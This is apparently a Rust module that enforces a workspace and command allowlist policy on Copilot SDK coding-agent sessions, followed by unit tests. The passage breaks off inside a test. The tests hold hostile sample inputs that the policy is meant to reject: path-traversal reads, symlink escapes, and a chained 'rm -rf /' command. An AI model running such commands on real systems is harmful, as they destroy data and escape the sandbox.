//! Workspace-scoped Workflows Agent Mode over the GitHub Copilot SDK.
//!
//! Runs `copilot --server --stdio` in [`ClientMode::CodingAgent`] inside a
//! caller-provided workspace directory, enforcing Sokki's safety boundaries via
//! an explicit [`PermissionHandler`]:
//!
//! - File reads and writes are allowed only inside the canonical workspace
//!   directory (with lexical + ancestor canonicalization and symlink-escape
//!   rejection), unless overridden with `--allow-all-paths` / `--allow-all`.
//! - Shell commands are allowed only when they match the configured command
//!   prefixes (e.g. `sokki search`, `sokki get`, `chmod +x`), with zero shell
//!   chaining, command substitution, redirections, URLs, or workspace-escaping
//!   paths, unless overridden with `--allow-all`.
//! - URL fetches, MCP tools, hooks, memory, custom tools, extensions, and
//!   unknown permission kinds are denied by default.
//! - Requests flagged `managedApprovalRequired: true` always return
//!   [`PermissionResult::user_not_available`] so enterprise managed policy is
//!   never bypassed headlessly.

use std::ffi::OsString;
use std::path::{Component, Path, PathBuf};
use std::sync::Arc;
use std::time::{Duration, Instant};

use async_trait::async_trait;
use copilot_sdk::handler::{PermissionHandler, PermissionResult};
use copilot_sdk::session_events::AssistantMessageData;
use copilot_sdk::{
    Client, ClientMode, CreateSessionFilesystemOptions, CreateSessionOptions, MessageOptions,
    PermissionRequestData, PermissionRequestKind, RequestId, SessionId, SessionPermissionOptions,
    SystemMessageConfig, WorkingDirectoryTrust,
};
use serde::Deserialize;
use serde_json::Value;

use crate::error::{self, CopilotError, FailureKind};
use crate::transport;
use crate::{Answer, Request, STARTUP_TIMEOUT};

/// Agent execution configuration for Workflows (`--agent copilot`).
pub struct AgentOptions<'a> {
    /// Working directory the agent may read and edit inside.
    pub dir: &'a Path,
    /// Allowed shell command prefixes (e.g. `&["sokki search", "sokki get"]`).
    pub commands: &'a [&'a str],
    /// Optional directory prepended to `PATH` (e.g. folder containing `sokki`).
    pub path_first: Option<&'a Path>,
    /// Optional user-edited policy flag tokens (`None` or empty = Sokki's
    /// default workspace + command policy).
    pub flags: Option<&'a [String]>,
}

/// Sokki's default visible policy flags for Copilot Workflows.
///
/// Shown in Settings › Workflows under the agent gear and parsed by
/// [`AgentPolicy::from_flags`] so the displayed safety rules match runtime
/// enforcement one-to-one.
pub fn default_agent_flags(commands: &[&str]) -> String {
    let mut parts = vec![
        "--allow-tools".to_string(),
        "Read,Edit,Write,Bash".to_string(),
        "--workspace-only".to_string(),
        "--deny-urls".to_string(),
    ];
    let cmds: Vec<&str> = commands
        .iter()
        .map(|s| s.trim())
        .filter(|s| !s.is_empty())
        .collect();
    if !cmds.is_empty() {
        parts.push("--allow-commands".to_string());
        parts.push(format!("\"{}\"", cmds.join(",")));
    }
    parts.join(" ")
}

/// Parsed permission policy enforced by [`AgentPermissionHandler`].
#[derive(Debug, Clone)]
pub struct AgentPolicy {
    pub workspace_dir: PathBuf,
    pub path_first: Option<PathBuf>,
    pub allow_read: bool,
    pub allow_write: bool,
    pub allow_shell: bool,
    pub workspace_only: bool,
    pub deny_urls: bool,
    pub allow_all: bool,
    pub allowed_commands: Vec<Vec<String>>,
}

impl AgentPolicy {
    /// Parse `flags` (or fall back to Sokki's defaults when empty) into an
    /// enforceable [`AgentPolicy`] anchored at `workspace_dir`.
    pub fn from_flags(
        workspace_dir: &Path,
        default_commands: &[&str],
        path_first: Option<&Path>,
        flags: Option<&str>,
    ) -> Result<Self, CopilotError> {
        let Some(raw) = flags.map(str::trim).filter(|s| !s.is_empty()) else {
            return Self::from_tokens(workspace_dir, default_commands, path_first, None);
        };
        let tokens = split_flags(raw)?;
        Self::from_tokens(workspace_dir, default_commands, path_first, Some(&tokens))
    }

    /// Parse pre-split flag tokens (as produced by `meeting_core::cli_llm::split_flags`)
    /// into an enforceable [`AgentPolicy`] anchored at `workspace_dir`.
    pub fn from_tokens(
        workspace_dir: &Path,
        default_commands: &[&str],
        path_first: Option<&Path>,
        tokens: Option<&[String]>,
    ) -> Result<Self, CopilotError> {
        let canonical_ws = canonicalize_best_effort(workspace_dir);
        let canonical_path_first = path_first.map(canonicalize_best_effort);

        let mut policy = Self {
            workspace_dir: canonical_ws,
            path_first: canonical_path_first,
            allow_read: true,
            allow_write: true,
            allow_shell: true,
            workspace_only: true,
            deny_urls: true,
            allow_all: false,
            allowed_commands: default_commands
                .iter()
                .filter_map(|c| parse_command_prefix(c))
                .collect(),
        };

        let Some(tokens) = tokens.filter(|t| !t.is_empty()) else {
            return Ok(policy);
        };

        let mut i = 0;
        let mut replaced_commands = false;
        while i < tokens.len() {
            match tokens[i].as_str() {
                "--allow-tools" => {
                    i += 1;
                    let val = tokens.get(i).ok_or_else(|| {
                        CopilotError::new(FailureKind::Failed, "--allow-tools requires a value")
                    })?;
                    policy.allow_read = false;
                    policy.allow_write = false;
                    policy.allow_shell = false;
                    for item in val.split(',').map(str::trim).filter(|s| !s.is_empty()) {
                        match item.to_ascii_lowercase().as_str() {
                            "read" => policy.allow_read = true,
                            "edit" | "write" => policy.allow_write = true,
                            "bash" | "shell" => policy.allow_shell = true,
                            other => {
                                return Err(CopilotError::new(
                                    FailureKind::Failed,
                                    format!("unknown Copilot agent tool in --allow-tools: {other}"),
                                ));
                            }
                        }
                    }
                }
                "--workspace-only" => {
                    policy.workspace_only = true;
                }
                "--allow-all-paths" => {
                    policy.workspace_only = false;
                }
                "--deny-urls" => {
                    policy.deny_urls = true;
                }
                "--allow-urls" => {
                    policy.deny_urls = false;
                }
                "--allow-commands" => {
                    i += 1;
                    let val = tokens.get(i).ok_or_else(|| {
                        CopilotError::new(FailureKind::Failed, "--allow-commands requires a value")
                    })?;
                    policy.allowed_commands =
                        val.split(',').filter_map(parse_command_prefix).collect();
                    replaced_commands = true;
                }
                "--allow-cmd" => {
                    i += 1;
                    let val = tokens.get(i).ok_or_else(|| {
                        CopilotError::new(FailureKind::Failed, "--allow-cmd requires a value")
                    })?;
                    if !replaced_commands {
                        // Keep default commands and append the extra prefix.
                    }
                    if let Some(prefix) = parse_command_prefix(val) {
                        policy.allowed_commands.push(prefix);
                    }
                }
                "--allow-all" => {
                    policy.allow_all = true;
                    policy.allow_read = true;
                    policy.allow_write = true;
                    policy.allow_shell = true;
                    policy.workspace_only = false;
                    policy.deny_urls = false;
                }
                other => {
                    return Err(CopilotError::new(
                        FailureKind::Failed,
                        format!("unknown Copilot agent flag: {other}"),
                    ));
                }
            }
            i += 1;
        }

        Ok(policy)
    }

    /// Evaluate a single SDK [`PermissionRequestData`] against this policy.
    pub fn evaluate(&self, data: &PermissionRequestData) -> PermissionResult {
        if data.managed_approval_required == Some(true) {
            return PermissionResult::user_not_available();
        }
        let payload = Value::from(data);
        if payload
            .get("managedApprovalRequired")
            .and_then(Value::as_bool)
            == Some(true)
        {
            return PermissionResult::user_not_available();
        }

        let kind = data.kind.or_else(|| {
            payload
                .get("kind")
                .and_then(Value::as_str)
                .and_then(parse_kind_str)
        });

        match kind {
            Some(PermissionRequestKind::Read) => self.eval_read(&payload),
            Some(PermissionRequestKind::Write) => self.eval_write(&payload),
            Some(PermissionRequestKind::Shell) => self.eval_shell(&payload),
            Some(PermissionRequestKind::Url) => self.eval_url(),
            Some(PermissionRequestKind::ExtensionLaunch | PermissionRequestKind::Unknown)
            | None => PermissionResult::reject(Some(
                "permission kind denied by Sokki workflow policy".into(),
            )),
            Some(
                PermissionRequestKind::Mcp
                | PermissionRequestKind::CustomTool
                | PermissionRequestKind::Memory
                | PermissionRequestKind::Hook,
            ) => {
                if self.allow_all {
                    PermissionResult::approve_once()
                } else {
                    PermissionResult::reject(Some(
                        "non-workspace tool denied by Sokki workflow policy".into(),
                    ))
                }
            }
            _ => PermissionResult::reject(Some(
                "unrecognized permission kind denied by Sokki workflow policy".into(),
            )),
        }
    }

    fn eval_read(&self, payload: &Value) -> PermissionResult {
        if !self.allow_read {
            return PermissionResult::reject(Some("read tool is disabled by policy".into()));
        }
        if self.allow_all {
            return PermissionResult::approve_once();
        }
        if is_sandbox_bypass(payload) {
            return PermissionResult::reject(Some(
                "sandbox bypass denied by Sokki workflow policy".into(),
            ));
        }
        if !self.workspace_only {
            return PermissionResult::approve_once();
        }
        let Some(raw_path) = payload
            .get("resolvedPath")
            .or_else(|| payload.get("path"))
            .and_then(Value::as_str)
            .filter(|s| !s.trim().is_empty())
        else {
            return PermissionResult::reject(Some(
                "read request missing target path; denied by Sokki workflow policy".into(),
            ));
        };
        if self.path_inside_workspace(raw_path) {
            PermissionResult::approve_once()
        } else {
            PermissionResult::reject(Some(
                "read outside the meeting workspace is denied by Sokki workflow policy".into(),
            ))
        }
    }

    fn eval_write(&self, payload: &Value) -> PermissionResult {
        if !self.allow_write {
            return PermissionResult::reject(Some("write tool is disabled by policy".into()));
        }
        if self.allow_all {
            return PermissionResult::approve_once();
        }
        if is_sandbox_bypass(payload) {
            return PermissionResult::reject(Some(
                "sandbox bypass denied by Sokki workflow policy".into(),
            ));
        }
        if !self.workspace_only {
            return PermissionResult::approve_once();
        }

        let mut paths = Vec::new();
        for key in ["resolvedPath", "fileName", "path"] {
            if let Some(p) = payload
                .get(key)
                .and_then(Value::as_str)
                .filter(|s| !s.trim().is_empty())
            {
                paths.push(p);
            }
        }
        if let Some(edits) = payload.get("fileEdits").and_then(Value::as_array) {
            for edit in edits {
                for side in ["before", "after"] {
                    if let Some(p) = edit
                        .get(side)
                        .and_then(|v| v.get("path"))
                        .and_then(Value::as_str)
                        .filter(|s| !s.trim().is_empty())
                    {
                        paths.push(p);
                    }
                }
            }
        }
        if paths.is_empty() {
            return PermissionResult::reject(Some(
                "write request missing target path; denied by Sokki workflow policy".into(),
            ));
        }
        if paths.into_iter().all(|p| self.path_inside_workspace(p)) {
            PermissionResult::approve_once()
        } else {
            PermissionResult::reject(Some(
                "write outside the meeting workspace is denied by Sokki workflow policy".into(),
            ))
        }
    }

    fn eval_shell(&self, payload: &Value) -> PermissionResult {
        if !self.allow_shell {
            return PermissionResult::reject(Some("shell tool is disabled by policy".into()));
        }
        if self.allow_all {
            return PermissionResult::approve_once();
        }
        if is_sandbox_bypass(payload) {
            return PermissionResult::reject(Some(
                "sandbox bypass denied by Sokki workflow policy".into(),
            ));
        }
        if self.deny_urls {
            if let Some(urls) = payload.get("possibleUrls").and_then(Value::as_array) {
                if !urls.is_empty() {
                    return PermissionResult::reject(Some(
                        "network/URL access in shell commands is denied by Sokki workflow policy"
                            .into(),
                    ));
                }
            }
        }
        if payload
            .get("hasWriteFileRedirection")
            .and_then(Value::as_bool)
            == Some(true)
        {
            return PermissionResult::reject(Some(
                "shell file redirection is denied; use file write tools inside the workspace"
                    .into(),
            ));
        }
        if self.workspace_only {
            if let Some(cwd) = payload
                .get("resolvedWorkingDirectory")
                .and_then(Value::as_str)
                .filter(|s| !s.trim().is_empty())
            {
                if !self.path_inside_workspace(cwd) {
                    return PermissionResult::reject(Some(
                        "shell working directory outside workspace denied by Sokki workflow policy"
                            .into(),
                    ));
                }
            }
            if let Some(paths) = payload.get("possiblePaths").and_then(Value::as_array) {
                for p in paths.iter().filter_map(Value::as_str) {
                    if !p.trim().is_empty() && !self.shell_path_allowed(p) {
                        return PermissionResult::reject(Some(
                            "shell path outside workspace denied by Sokki workflow policy".into(),
                        ));
                    }
                }
            }
            if let Some(resolved) = payload.get("resolvedPaths").and_then(Value::as_object) {
                for p in resolved.values().filter_map(Value::as_str) {
                    if !p.trim().is_empty() && !self.shell_path_allowed(p) {
                        return PermissionResult::reject(Some(
                            "resolved shell path outside workspace denied by Sokki workflow policy"
                                .into(),
                        ));
                    }
                }
            }
        }

        let Some(cmd_text) = payload
            .get("fullCommandText")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
        else {
            return PermissionResult::reject(Some(
                "shell request missing command text; denied by Sokki workflow policy".into(),
            ));
        };

        if !self.shell_command_allowed(cmd_text) {
            return PermissionResult::reject(Some(
                "shell command is not in Sokki's allowlist for this workflow".into(),
            ));
        }

        // Defense in depth: if the runtime also parsed command identifiers,
        // verify every command identifier matches an allowed prefix too.
        if let Some(cmds) = payload.get("commands").and_then(Value::as_array) {
            for entry in cmds {
                if let Some(ident) = entry.get("identifier").and_then(Value::as_str) {
                    if !self.command_identifier_allowed(ident) {
                        return PermissionResult::reject(Some(
                            "subcommand is not in Sokki's allowlist for this workflow".into(),
                        ));
                    }
                }
            }
        }

        PermissionResult::approve_once()
    }

    fn eval_url(&self) -> PermissionResult {
        if self.allow_all || !self.deny_urls {
            PermissionResult::approve_once()
        } else {
            PermissionResult::reject(Some("URL access is denied by Sokki workflow policy".into()))
        }
    }

    fn path_inside_workspace(&self, raw: &str) -> bool {
        let p = Path::new(raw);
        let candidate = if p.is_absolute() {
            p.to_path_buf()
        } else {
            self.workspace_dir.join(p)
        };
        let normalized = normalize_lexical(&candidate);

        // If the exact target exists as a symlink, resolve its target and
        // ensure it does not escape the workspace.
        let resolved = canonicalize_best_effort(&normalized);
        if !resolved.starts_with(&self.workspace_dir) {
            return false;
        }
        // Also ensure no existing parent component is a symlink escaping the
        // workspace.
        let mut cur = normalized.as_path();
        while !cur.exists() {
            let Some(parent) = cur.parent() else {
                break;
            };
            cur = parent;
        }
        if cur.exists() {
            let Ok(canon) = std::fs::canonicalize(cur) else {
                return false;
            };
            if !canon.starts_with(&self.workspace_dir) {
                return false;
            }
        }
        true
    }

    fn shell_path_allowed(&self, raw: &str) -> bool {
        if self.path_inside_workspace(raw) {
            return true;
        }
        // Allow referencing an allowed command binary inside `path_first`
        // (e.g. `/Applications/Sokki.app/.../sokki`).
        if let Some(dir) = &self.path_first {
            let canon = canonicalize_best_effort(Path::new(raw));
            if canon.parent() == Some(dir.as_path()) {
                if let Some(name) = canon.file_name().and_then(|n| n.to_str()) {
                    return self
                        .allowed_commands
                        .iter()
                        .any(|prefix| prefix.first().is_some_and(|bin| bin_matches(name, bin)));
                }
            }
        }
        false
    }

    fn shell_command_allowed(&self, cmd_text: &str) -> bool {
        if self.allowed_commands.is_empty() {
            return false;
        }
        if has_forbidden_shell_syntax(cmd_text) {
            return false;
        }
        let Ok(argv) = split_flags(cmd_text) else {
            return false;
        };
        if argv.is_empty() {
            return false;
        }
        self.argv_matches_allowlist(&argv)
    }

    fn command_identifier_allowed(&self, ident: &str) -> bool {
        let Ok(argv) = split_flags(ident.trim()) else {
            return false;
        };
        let Some(first) = argv.first() else {
            return false;
        };
        self.allowed_commands.iter().any(|prefix| {
            let Some(bin) = prefix.first() else {
                return false;
            };
            if !self.program_matches(first, bin) {
                return false;
            }
            // Runtime identifiers may be just the program name (e.g. "sokki")
            // or program + subcommand (e.g. "sokki search").
            if argv.len() == 1 {
                true
            } else {
                argv.len() >= prefix.len() && argv[1..prefix.len()] == prefix[1..]
            }
        })
    }

    fn argv_matches_allowlist(&self, argv: &[String]) -> bool {
        self.allowed_commands.iter().any(|prefix| {
            if prefix.is_empty() || argv.len() < prefix.len() {
                return false;
            }
            self.program_matches(&argv[0], &prefix[0]) && argv[1..prefix.len()] == prefix[1..]
        })
    }

    fn program_matches(&self, invoked: &str, allowed_bin: &str) -> bool {
        if bin_matches(invoked, allowed_bin) {
            return true;
        }
        // Allow explicit path to the binary inside `path_first` (e.g.
        // `/Applications/Sokki.app/.../sokki`).
        if let Some(dir) = &self.path_first {
            let p = Path::new(invoked);
            if p.is_absolute() {
                let canon = canonicalize_best_effort(p);
                if canon.parent() == Some(dir.as_path()) {
                    if let Some(name) = canon.file_name().and_then(|n| n.to_str()) {
                        return bin_matches(name, allowed_bin);
                    }
                }
            }
        }
        false
    }
}

struct AgentPermissionHandler {
    policy: AgentPolicy,
}

#[async_trait]
impl PermissionHandler for AgentPermissionHandler {
    async fn handle(
        &self,
        _session_id: SessionId,
        _request_id: RequestId,
        data: PermissionRequestData,
    ) -> PermissionResult {
        self.policy.evaluate(&data)
    }
}

/// Run a workspace-scoped Copilot SDK agent session (for Workflows).
pub(crate) async fn run_agent_async(
    req: &Request<'_>,
    agent: &AgentOptions<'_>,
) -> Result<Answer, CopilotError> {
    let started = Instant::now();
    let policy =
        AgentPolicy::from_tokens(agent.dir, agent.commands, agent.path_first, agent.flags)?;
    let env_path = build_agent_path(agent.path_first, req.env_path);

    let (client, guard, work_dir, config_dir) = transport::spawn_client_with_options(
        req.binary,
        req.background,
        STARTUP_TIMEOUT,
        env_path.as_deref(),
        ClientMode::CodingAgent,
        Some(agent.dir),
    )
    .await?;

    let result = run_agent_on_client(&client, req, &policy, &work_dir, &config_dir, started).await;
    let stderr = guard.stderr_summary();
    guard.shutdown(client).await;

    result.map_err(|e| {
        if e.failure == FailureKind::Failed && !stderr.is_empty() {
            error::classify_error(&e.detail, &stderr)
        } else {
            e
        }
    })
}

async fn run_agent_on_client(
    client: &Client,
    req: &Request<'_>,
    policy: &AgentPolicy,
    work_dir: &Path,
    config_dir: &Path,
    started: Instant,
) -> Result<Answer, CopilotError> {
    let mut opts = CreateSessionOptions::default();
    opts.working_directory = Some(work_dir.to_path_buf());
    opts.config_directory = Some(config_dir.to_path_buf());
    opts.enable_config_discovery = Some(false);
    opts.mcp.servers = Some(Default::default());
    opts.filesystem = CreateSessionFilesystemOptions::new()
        .with_trust_working_directory(WorkingDirectoryTrust::Session);
    opts.permissions =
        SessionPermissionOptions::new().with_on_request(Arc::new(AgentPermissionHandler {
            policy: policy.clone(),
        }));

    if policy.deny_urls && !policy.allow_all {
        opts.tools = opts
            .tools
            .with_excluded_tools(["web_fetch", "fetch_url", "web_search"]);
    }

    let requested_model = req.model.trim();
    if !requested_model.is_empty() && !requested_model.eq_ignore_ascii_case("auto") {
        opts.model = Some(requested_model.to_string());
    }

    if !req.system.is_empty() {
        opts.system_message = Some(
            SystemMessageConfig::new()
                .with_mode("append")
                .with_content(req.system),
        );
    }

    let session = tokio::time::timeout(STARTUP_TIMEOUT, client.create_session(opts))
        .await
        .map_err(|_| CopilotError::new(FailureKind::Timeout, "session creation timed out"))?
        .map_err(|e| error::classify_error(&e.to_string(), ""))?;

    let mut msg = MessageOptions::new(req.prompt);
    msg.wait_timeout = Some(req.timeout);
    if let Some(schema) = req.schema {
        msg = msg.with_response_schema(schema.clone());
    }

    let send_res = tokio::time::timeout(
        req.timeout + Duration::from_secs(2),
        session.send_and_wait(msg),
    )
    .await;
    let _ = tokio::time::timeout(Duration::from_secs(2), session.disconnect()).await;

    let event = match send_res {
        Ok(Ok(Some(ev))) => ev,
        Ok(Ok(None)) => {
            return Err(CopilotError::new(
                FailureKind::Failed,
                "Copilot agent session ended without an assistant response",
            ));
        }
        Ok(Err(e)) => return Err(error::classify_error(&e.to_string(), "")),
        Err(_) => {
            return Err(CopilotError::new(
                FailureKind::Timeout,
                "Copilot agent request timed out",
            ));
        }
    };

    let data = AssistantMessageData::deserialize(&event.data).map_err(|e| {
        CopilotError::new(
            FailureKind::Failed,
            format!("failed to decode assistant message: {e}"),
        )
    })?;

    let text = if req.schema.is_some() {
        error::extract_json_payload(&data.content)?
    } else {
        let trimmed = data.content.trim().to_string();
        if trimmed.is_empty() {
            return Err(CopilotError::new(
                FailureKind::Failed,
                "Copilot agent returned an empty response",
            ));
        }
        trimmed
    };

    let model = data
        .model
        .filter(|m| !m.trim().is_empty())
        .unwrap_or_else(|| {
            if requested_model.is_empty() {
                "auto".to_string()
            } else {
                requested_model.to_string()
            }
        });

    Ok(Answer {
        text,
        model,
        elapsed: started.elapsed(),
    })
}

fn build_agent_path(path_first: Option<&Path>, env_path: Option<&str>) -> Option<String> {
    let mut dirs: Vec<PathBuf> = Vec::new();
    if let Some(first) = path_first {
        dirs.push(first.to_path_buf());
    }
    if let Some(base) = env_path.filter(|p| !p.trim().is_empty()) {
        dirs.extend(std::env::split_paths(base));
    } else if let Some(inherited) = std::env::var_os("PATH") {
        dirs.extend(std::env::split_paths(&inherited));
    }
    if dirs.is_empty() {
        return None;
    }
    std::env::join_paths(dirs)
        .ok()
        .and_then(|s: OsString| s.into_string().ok())
}

fn is_sandbox_bypass(payload: &Value) -> bool {
    payload.get("requestSandboxBypass").and_then(Value::as_bool) == Some(true)
}

fn parse_kind_str(s: &str) -> Option<PermissionRequestKind> {
    match s {
        "shell" => Some(PermissionRequestKind::Shell),
        "write" => Some(PermissionRequestKind::Write),
        "read" => Some(PermissionRequestKind::Read),
        "url" => Some(PermissionRequestKind::Url),
        "mcp" => Some(PermissionRequestKind::Mcp),
        "custom-tool" => Some(PermissionRequestKind::CustomTool),
        "memory" => Some(PermissionRequestKind::Memory),
        "hook" => Some(PermissionRequestKind::Hook),
        "extension-launch" => Some(PermissionRequestKind::ExtensionLaunch),
        _ => Some(PermissionRequestKind::Unknown),
    }
}

fn parse_command_prefix(s: &str) -> Option<Vec<String>> {
    let parts: Vec<String> = s.split_whitespace().map(str::to_string).collect();
    if parts.is_empty() {
        None
    } else {
        Some(parts)
    }
}

fn bin_matches(invoked: &str, allowed: &str) -> bool {
    #[cfg(windows)]
    {
        let a = invoked.strip_suffix(".exe").unwrap_or(invoked);
        let b = allowed.strip_suffix(".exe").unwrap_or(allowed);
        a.eq_ignore_ascii_case(b)
    }
    #[cfg(not(windows))]
    {
        invoked == allowed
    }
}

/// Shell-like quote splitting matching `meeting_core::cli_llm::split_flags`.
pub fn split_flags(line: &str) -> Result<Vec<String>, CopilotError> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut started = false;
    let mut quote: Option<char> = None;
    let mut chars = line.chars();
    while let Some(c) = chars.next() {
        match quote {
            Some('\'') => {
                if c == '\'' {
                    quote = None;
                } else {
                    cur.push(c);
                }
            }
            Some('"') => match c {
                '"' => quote = None,
                '\\' => {
                    let Some(next) = chars.next() else {
                        return Err(CopilotError::new(
                            FailureKind::Failed,
                            "dangling escape in Copilot agent flags",
                        ));
                    };
                    cur.push(next);
                }
                _ => cur.push(c),
            },
            None => match c {
                '\'' | '"' => {
                    quote = Some(c);
                    started = true;
                }
                '\\' => {
                    let Some(next) = chars.next() else {
                        return Err(CopilotError::new(
                            FailureKind::Failed,
                            "dangling escape in Copilot agent flags",
                        ));
                    };
                    cur.push(next);
                    started = true;
                }
                c if c.is_whitespace() => {
                    if started {
                        out.push(std::mem::take(&mut cur));
                        started = false;
                    }
                }
                _ => {
                    cur.push(c);
                    started = true;
                }
            },
            Some(_) => unreachable!(),
        }
    }
    if quote.is_some() {
        return Err(CopilotError::new(
            FailureKind::Failed,
            "unclosed quote in Copilot agent flags",
        ));
    }
    if started {
        out.push(cur);
    }
    Ok(out)
}

/// Reject shell metacharacters that could chain commands, invoke subshells,
/// perform command substitution, or redirect I/O.
fn has_forbidden_shell_syntax(cmd: &str) -> bool {
    let mut quote: Option<char> = None;
    let mut chars = cmd.chars().peekable();
    while let Some(c) = chars.next() {
        if matches!(c, '\n' | '\r' | '\0') {
            return true;
        }
        match quote {
            Some('\'') => {
                if c == '\'' {
                    quote = None;
                }
            }
            Some('"') => match c {
                '"' => quote = None,
                '\\' => {
                    let _ = chars.next();
                }
                '`' => return true,
                '$' if matches!(chars.peek(), Some('(' | '{')) => return true,
                _ => {}
            },
            None => match c {
                '\'' | '"' => quote = Some(c),
                '\\' => {
                    let _ = chars.next();
                }
                ';' | '|' | '&' | '`' | '>' | '<' | '(' | ')' => return true,
                '$' if matches!(chars.peek(), Some('(' | '{')) => return true,
                _ => {}
            },
            Some(_) => unreachable!(),
        }
    }
    quote.is_some()
}

fn normalize_lexical(path: &Path) -> PathBuf {
    let mut out = PathBuf::new();
    for comp in path.components() {
        match comp {
            Component::CurDir => {}
            Component::ParentDir => {
                out.pop();
            }
            other => out.push(other),
        }
    }
    out
}

fn canonicalize_best_effort(path: &Path) -> PathBuf {
    if let Ok(c) = std::fs::canonicalize(path) {
        return c;
    }
    let norm = normalize_lexical(path);
    let mut tail = Vec::new();
    let mut cur = norm.as_path();
    while !cur.exists() {
        if let Some(name) = cur.file_name() {
            tail.push(name.to_os_string());
        }
        let Some(parent) = cur.parent() else {
            return norm;
        };
        cur = parent;
    }
    let mut base = std::fs::canonicalize(cur).unwrap_or_else(|_| cur.to_path_buf());
    for part in tail.into_iter().rev() {
        base.push(part);
    }
    base
}

#[cfg(test)]
mod tests {
    use super::*;
    use copilot_sdk::PermissionDecision;
    use serde_json::json;

    fn is_approved(res: &PermissionResult) -> bool {
        matches!(
            res,
            PermissionResult::Decision {
                decision: PermissionDecision::ApproveOnce(_),
                ..
            }
        )
    }

    fn is_rejected(res: &PermissionResult) -> bool {
        matches!(
            res,
            PermissionResult::Decision {
                decision: PermissionDecision::Reject(_),
                ..
            }
        )
    }

    fn is_user_not_available(res: &PermissionResult) -> bool {
        matches!(
            res,
            PermissionResult::Decision {
                decision: PermissionDecision::UserNotAvailable(_),
                ..
            }
        )
    }

    fn make_req(kind: PermissionRequestKind, inner: Value) -> PermissionRequestData {
        PermissionRequestData {
            kind: Some(kind),
            extra: json!({ "permissionRequest": inner }),
            ..Default::default()
        }
    }

    #[test]
    fn default_flags_roundtrip_into_policy() {
        let dir = std::env::temp_dir().join(format!("sokki-agent-flags-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();

        let flags = default_agent_flags(&["sokki search", "sokki get"]);
        assert!(flags.contains("--workspace-only"));
        assert!(flags.contains("--deny-urls"));
        assert!(flags.contains("sokki search,sokki get"));

        let policy = AgentPolicy::from_flags(&dir, &[], None, Some(&flags)).unwrap();
        assert!(policy.workspace_only);
        assert!(policy.deny_urls);
        assert!(!policy.allow_all);
        assert_eq!(
            policy.allowed_commands,
            vec![
                vec!["sokki".to_string(), "search".to_string()],
                vec!["sokki".to_string(), "get".to_string()],
            ]
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn policy_rejects_unbalanced_or_unknown_flags() {
        let dir = std::env::temp_dir();
        assert!(
            AgentPolicy::from_flags(&dir, &[], None, Some("--allow-commands \"unclosed")).is_err()
        );
        assert!(AgentPolicy::from_flags(&dir, &[], None, Some("--bogus-flag")).is_err());
    }

    #[test]
    fn enforces_workspace_read_and_write_and_blocks_escapes() {
        let root = std::env::temp_dir().join(format!("sokki-agent-ws-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let ws = root.join("workspace");
        let outside = root.join("outside");
        std::fs::create_dir_all(ws.join("sub")).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join("secret.txt"), "top-secret").unwrap();

        let policy = AgentPolicy::from_flags(&ws, &["sokki search"], None, None).unwrap();

        // Inside workspace: approved.
        let r_ok = make_req(
            PermissionRequestKind::Read,
            json!({ "kind": "read", "path": "sub/notes.md" }),
        );
        assert!(is_approved(&policy.evaluate(&r_ok)));

        let w_ok = make_req(
            PermissionRequestKind::Write,
            json!({ "kind": "write", "fileName": ws.join("sub/draft.md").to_string_lossy() }),
        );
        assert!(is_approved(&policy.evaluate(&w_ok)));

        // Parent traversal outside workspace: rejected.
        let r_escape = make_req(
            PermissionRequestKind::Read,
            json!({ "kind": "read", "path": "../outside/secret.txt" }),
        );
        assert!(is_rejected(&policy.evaluate(&r_escape)));

        let w_escape = make_req(
            PermissionRequestKind::Write,
            json!({ "kind": "write", "fileName": outside.join("pwn.txt").to_string_lossy() }),
        );
        assert!(is_rejected(&policy.evaluate(&w_escape)));

        // Missing path: fail closed.
        let w_missing = make_req(PermissionRequestKind::Write, json!({ "kind": "write" }));
        assert!(is_rejected(&policy.evaluate(&w_missing)));

        // Symlink inside workspace pointing outside: rejected.
        #[cfg(unix)]
        {
            let link = ws.join("escape-link");
            std::os::unix::fs::symlink(&outside, &link).unwrap();
            let r_sym = make_req(
                PermissionRequestKind::Read,
                json!({ "kind": "read", "path": link.join("secret.txt").to_string_lossy() }),
            );
            assert!(is_rejected(&policy.evaluate(&r_sym)));
            let w_sym = make_req(
                PermissionRequestKind::Write,
                json!({ "kind": "write", "fileName": link.join("new.txt").to_string_lossy() }),
            );
            assert!(is_rejected(&policy.evaluate(&w_sym)));
        }

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn enforces_shell_allowlist_and_blocks_chaining_urls_and_redirection() {
        let root = std::env::temp_dir().join(format!("sokki-agent-sh-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let ws = root.join("workspace");
        let bin_dir = root.join("bin");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::create_dir_all(&bin_dir).unwrap();
        let sokki_bin = bin_dir.join("sokki");
        std::fs::write(&sokki_bin, "#!/bin/sh\n").unwrap();

        let policy = AgentPolicy::from_flags(
            &ws,
            &["sokki search", "sokki get", "chmod +x"],
            Some(&bin_dir),
            None,
        )
        .unwrap();

        // Allowed command.
        let ok = make_req(
            PermissionRequestKind::Shell,
            json!({
                "kind": "shell",
                "fullCommandText": "sokki search \"budget Q4\"",
                "commands": [{"identifier": "sokki search", "readOnly": true}],
                "hasWriteFileRedirection": false,
                "possiblePaths": [],
                "possibleUrls": []
            }),
        );
        assert!(is_approved(&policy.evaluate(&ok)));

        // Allowed via full path inside path_first.
        let ok_full = make_req(
            PermissionRequestKind::Shell,
            json!({
                "kind": "shell",
                "fullCommandText": format!("{} get m-123", sokki_bin.display()),
                "hasWriteFileRedirection": false,
                "possiblePaths": [sokki_bin.to_string_lossy()],
                "possibleUrls": []
            }),
        );
        assert!(is_approved(&policy.evaluate(&ok_full)));

        // Disallowed subcommand.
        let bad_sub = make_req(
            PermissionRequestKind::Shell,
            json!({
                "kind": "shell",
                "fullCommandText": "sokki config set llm_provider evil",
                "hasWriteFileRedirection": false,
                "possiblePaths": [],
                "possibleUrls": []
            }),
        );
        assert!(is_rejected(&policy.evaluate(&bad_sub)));

        // Chaining / substitution / redirection attacks: all rejected.
        for evil in [
            "sokki search foo && rm -rf /",
